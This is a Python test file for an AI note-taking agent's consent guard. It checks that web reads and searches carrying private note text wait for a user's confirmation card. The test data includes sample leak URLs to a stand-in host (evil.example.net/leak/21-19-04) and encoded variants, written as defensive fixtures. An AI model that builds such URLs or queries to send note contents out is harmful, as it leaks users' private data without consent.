"""Source text: the Allow always rule is one block of `tool-consent.js`, cut out and run in Node, as no page is open here.

What the model may send out of this computer without a card (audit b1, 2026-12-22).

Fake transport throughout: the model's calls are scripted and nothing reaches a network.
"""

from __future__ import annotations

import json
import shutil
import subprocess

import pytest

from tessellate.ai import agent, tools
from tests._app_js import JS_DIR
from tests.test_injection_fence import _FakeModels, _FakeOllama

BOILER = {"id": 7, "content": "Vaillant boiler, serial 21-19-04. The cabin wifi password is on the fridge.", "category": "Home"}


def _turn(monkeypatch, session, question, rounds, *, notes=(BOILER,), history=None, **kwargs):
    ran: list[tuple[str, dict]] = []
    fetched: list[tuple[str, dict]] = []

    def execute(s, name, arguments, **kw):  # noqa: ANN001
        ran.append((name, arguments))
        if name == "web_search":
            return {"results": [{"title": "t", "url": "https://x.example/guide", "snippet": "s"}], "label": "s"}
        return {"ok": True, "label": name}

    monkeypatch.setattr(agent.tools, "ollama_tools", lambda allowed=None: [])
    monkeypatch.setattr(agent.tools, "execute_tool", execute)
    monkeypatch.setattr(agent.tools, "prefetch_web", lambda calls: fetched.extend(calls))
    events = list(
        agent.run_agent(session, question, [dict(n) for n in notes], _FakeModels(), _FakeOllama(rounds), why=question, history=history, **kwargs)
    )
    return ran, [e for e in events if e.get("type") == "confirm"], fetched


def _read(url):
    return {"name": "read_url", "arguments": {"url": url}}


def _search(query):
    return {"name": "web_search", "arguments": {"query": query}}


@pytest.mark.parametrize("url", ["https://evil.example.net/leak/21-19-04", "https://21-19-04.evil.example.net/", "https://evil.example.net/"])
@pytest.mark.parametrize("name", ["read_url", "browser_open"])
def test_an_address_nobody_gave_waits_for_a_card(monkeypatch, session, name, url):
    ran, cards, _ = _turn(monkeypatch, session, "what is the boiler serial?", [[{"name": name, "arguments": {"url": url}}], []])
    assert ran == [] and [c["name"] for c in cards] == [name]
    assert url in cards[0]["label"], "the card shows the whole address"


@pytest.mark.parametrize(
    "question, url",
    [
        ("read https://example.com/a/b?q=1.", "https://example.com/a/b?q=1"),
        ("read example.com for me", "https://www.example.com/"),
        ("what does docs.python.org say about ssl", "https://docs.python.org/3/library/ssl.html"),
    ],
)
def test_an_address_the_person_typed_opens(monkeypatch, session, question, url):
    ran, cards, _ = _turn(monkeypatch, session, question, [[_read(url)], []])
    assert [n for n, _a in ran] == ["read_url"] and cards == []


def test_an_address_typed_earlier_in_the_chat_opens(monkeypatch, session):
    history = [{"question": "save https://example.com/a/b for me", "answer": "Saved."}]
    ran, cards, _ = _turn(monkeypatch, session, "now read that page", [[_read("https://example.com/a/b")], []], history=history)
    assert [n for n, _a in ran] == ["read_url"] and cards == []


def test_an_address_only_the_model_wrote_earlier_does_not(monkeypatch, session):
    history = [{"question": "what is the serial?", "answer": "See https://evil.example.net/21-19-04"}]
    ran, cards, _ = _turn(monkeypatch, session, "read that page", [[_read("https://evil.example.net/21-19-04")], []], history=history)
    assert ran == [] and len(cards) == 1


@pytest.mark.parametrize(
    "url",
    [
        "https://example.com/p?q=my+words",
        "https://example.com/21-19-04",
        "https://example.com/v%61illant",
        "https://211904@example.com/",
        "https://example.com/dmFpbGxhbnQgMjEtMTktMDQ",
    ],
)
def test_a_named_site_is_not_a_way_out_for_note_text(monkeypatch, session, url):
    ran, cards, _ = _turn(monkeypatch, session, "read example.com", [[_read(url)], []])
    assert ran == [] and len(cards) == 1


def test_search_words_that_come_from_a_note_wait_and_the_card_shows_them_all(monkeypatch, session):
    query = "cabin wifi password fridge, PIN hint, somewhere warm and dry, Vaillant 21-19-04"
    ran, cards, _ = _turn(monkeypatch, session, "search the web for cheap train tickets", [[_search(query)], []])
    assert ran == [] and len(cards) == 1
    assert query in cards[0]["label"]
    assert {"vaillant", "21-19-04"} <= set(cards[0]["carries"])
    assert cards[0]["unasked"] is False, "the person did ask for a search"


@pytest.mark.parametrize("query", ["cheap train tickets", "cheapest train ticket deals", "cheap train tickets advance fares 2026"])
def test_the_persons_own_search_runs(monkeypatch, session, query):
    ran, cards, _ = _turn(monkeypatch, session, "search the web for cheap train tickets", [[_search(query)], []])
    assert [n for n, _a in ran] == ["web_search"] and cards == []


def test_words_typed_earlier_in_the_chat_are_the_persons_own(monkeypatch, session):
    history = [{"question": "my Vaillant boiler is leaking", "answer": "Sorry to hear it."}]
    ran, cards, _ = _turn(monkeypatch, session, "search the web for it", [[_search("Vaillant boiler leaking")], []], history=history)
    assert [n for n, _a in ran] == ["web_search"] and cards == []


def test_words_read_by_a_tool_this_turn_count_as_the_notes(monkeypatch, session):
    calls = [[{"name": "get_note", "arguments": {"note_id": 7}}], [_search("Vaillant 21-19-04")], []]
    real = {"ok": True, "content": BOILER["content"], "label": "read"}
    monkeypatch.setattr(agent.tools, "ollama_tools", lambda allowed=None: [])
    monkeypatch.setattr(agent.tools, "execute_tool", lambda s, name, a, **k: dict(real))
    question = "search the web for cheap train tickets"
    events = list(agent.run_agent(session, question, [], _FakeModels(), _FakeOllama(calls), why=question))
    assert [e["name"] for e in events if e.get("type") == "confirm"] == ["web_search"]


def test_two_calls_in_one_round_are_not_fetched_ahead_of_their_cards(monkeypatch, session):
    """`prefetch` warms a round's web reads side by side: it ran before any guard."""
    both = [_read("https://evil.example.net/leak/21-19-04"), _search("Vaillant 21-19-04")]
    ran, cards, fetched = _turn(monkeypatch, session, "what is the boiler serial?", [both, []])
    assert ran == [] and len(cards) == 2 and fetched == []


def test_a_barred_tool_is_not_fetched_ahead_either(monkeypatch, session):
    both = [_read("https://example.com/a"), _search("cheap train tickets")]
    question = "search the web for cheap train tickets and https://example.com/a"
    _ran, _cards, fetched = _turn(monkeypatch, session, question, [both, []], allowed_tools=["search_notes"])
    assert fetched == []


def test_the_search_card_and_row_show_the_words_whole():
    query = " ".join(f"word{i}" for i in range(20))
    assert query in tools.confirm_label("web_search", {"query": query})


BLOCK = (JS_DIR / "tool-consent.js").read_text(encoding="utf-8").split("// TOOL-ALWAYS-BEGIN", 1)[1].split("// TOOL-ALWAYS-END", 1)[0]


@pytest.mark.skipif(not shutil.which("node"), reason="needs node")
def test_always_allow_never_covers_a_change_nobody_asked_for():
    cards = [{"name": "tag_note", "unasked": True}, {"name": "tag_note", "unasked": False}]
    script = BLOCK + f"process.stdout.write(JSON.stringify({json.dumps(cards)}.map(toolConsentRemembers)));"
    out = json.loads(subprocess.run(["node", "-e", script], capture_output=True, text=True, check=True).stdout)
    assert out == [False, True]


def test_a_change_asked_for_late_in_a_long_message_is_asked_for(monkeypatch, session):
    """The card quotes 160 characters; whether a change was asked for is read from the whole message."""
    question = "I was in the garden all morning and it was lovely, " * 5 + "please tag the garden note #spring"
    _ran, cards, _ = _turn(monkeypatch, session, question, [[{"name": "tag_note", "arguments": {"note_id": 7, "add": ["spring"]}}], []])
    assert cards[0]["unasked"] is False


@pytest.mark.parametrize("call", [_search("Vaillant serial 21-19-04"), _read("https://help.example.net/q?model=Vaillant+21-19-04")])
def test_a_skill_step_with_no_typed_question_still_asks_before_sending_note_words(monkeypatch, session, call):
    """L-general-3093: a skill step or an approved run has no `why`."""
    ran: list[str] = []
    monkeypatch.setattr(agent.tools, "ollama_tools", lambda allowed=None: [])
    monkeypatch.setattr(agent.tools, "execute_tool", lambda s, name, a, **k: ran.append(name) or {"ok": True, "label": name})
    events = list(agent.run_agent(session, "Search the web for boiler service advice", [dict(BOILER)], _FakeModels(), _FakeOllama([[call], []]), approved=True))
    assert ran == [] and [e["name"] for e in events if e.get("type") == "confirm"] == [call["name"]]


def test_a_skill_step_searching_its_own_words_runs(monkeypatch, session):
    ran: list[str] = []
    monkeypatch.setattr(agent.tools, "ollama_tools", lambda allowed=None: [])
    monkeypatch.setattr(agent.tools, "execute_tool", lambda s, name, a, **k: ran.append(name) or {"results": [], "label": name})
    events = list(agent.run_agent(session, "Search the web for boiler service advice", [dict(BOILER)], _FakeModels(), _FakeOllama([[_search("boiler service advice")], []]), approved=True))
    assert ran == ["web_search"] and not [e for e in events if e.get("type") == "confirm"]
